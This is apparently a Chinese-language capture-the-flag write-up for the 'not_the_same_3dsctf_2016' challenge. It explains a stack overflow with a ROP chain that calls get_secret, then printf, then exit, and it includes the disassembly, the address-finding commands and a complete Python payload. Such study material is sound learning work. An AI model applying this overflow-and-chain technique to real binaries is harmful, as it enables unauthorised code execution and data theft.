# 08 same（not_the_same_3dsctf_2016）

## 考点
**两段链**：先调 `get_secret` 把 flag 读进 `.bss`，再调 `printf` 把它打出来。

## 卡在哪
单跳 `get_secret` 只得到 `timeout: the monitored command dumped core`。

原因：`get_secret` 从头到尾**只读不打印**。

```asm
080489a0 <get_secret>:
 push %esi ; sub $0x18,%esp
 movl $0x80cf91b,0x4(%esp)      # "r"
 movl $0x80bc2a8,(%esp)         # "flag.txt"
 call _IO_new_fopen
 mov  %eax,%esi
 mov  %esi,0x8(%esp)
 movl $0x2d,0x4(%esp)           # 45 字节
 movl $0x80eca2d,(%esp)         # .bss 缓冲区
 call _IO_fgets                 # ← 只读
 mov  %esi,(%esp)
 call _IO_new_fclose
 ret                            # 直接返回，没有 puts / printf / write
```

**数据到了内存，但没人把它送到屏幕上。** 所以要再接一个打印函数。

## 怎么想通
1. 静态链接的二进制，`nm` 里全是 libc 符号，看不出后门 →
   用 `nm same | grep " T "` 过滤，得到 `080489a0 T get_secret`、`080489e0 T main`
2. `objdump -d same | grep "call.*get_secret"` 输出为空 → **没有任何人调用它** = 作者留的入口
3. 读它的反汇编 → 只 `fopen` + `fgets` + `fclose`
4. 缺「打印」这一步 → 自己接一个 `printf`，参数就是那个 `.bss` 地址

## payload
```python
payload  = b"A" * 45              # buf 到返回地址：0x3c - 0xf = 45
payload += p32(0x080489a0)        # ① 覆盖 main 的返回地址 → get_secret
payload += p32(0x0804f0a0)        # ② get_secret 返回后跳到这里 → printf
payload += p32(0x0804e660)        # ③ printf 的返回地址 → exit
payload += p32(0x80eca2d)         # ④ printf 的第 1 个参数 = .bss 里的 flag
```

### 为什么第 ③ 格是 exit，不是垃圾
`printf` 打印完要 `ret`。那格如果放 `p32(0)`，就跳到地址 0 → 段错误 →
进程被杀 → **stdout 缓冲区里的 flag 一起消失**。

`exit` 会先 flush 缓冲区再退出，flag 才留得住。
这和 05 题（`get_flag` + `exit`）是同一个知识点，换了道题。

## 地址是怎么找的
| 要找 | 在哪 | 命令 |
|---|---|---|
| 函数（有名字） | 符号表 | `nm same \| grep -iE " (printf\|exit)$"` |
| 缓冲区（没名字） | 指令里的立即数 | `objdump -d same \| sed -n '/<get_secret>:/,/^$/p'` |
| 段范围（核对） | 段表 | `readelf -S same \| grep -A1 ".bss"` |

`.bss`：`0x080ebf80` + `0xe0c`，`0x80eca2d` 落在这个区间 ✅

## 一句话记法
> payload 不是在「填内存」，是在「排一张表」：谁的返回值、谁的参数，一格一格摆好。
> `esp` 每次 `ret` 或 `pop` 往上走一格，走到哪格就吃掉哪格。
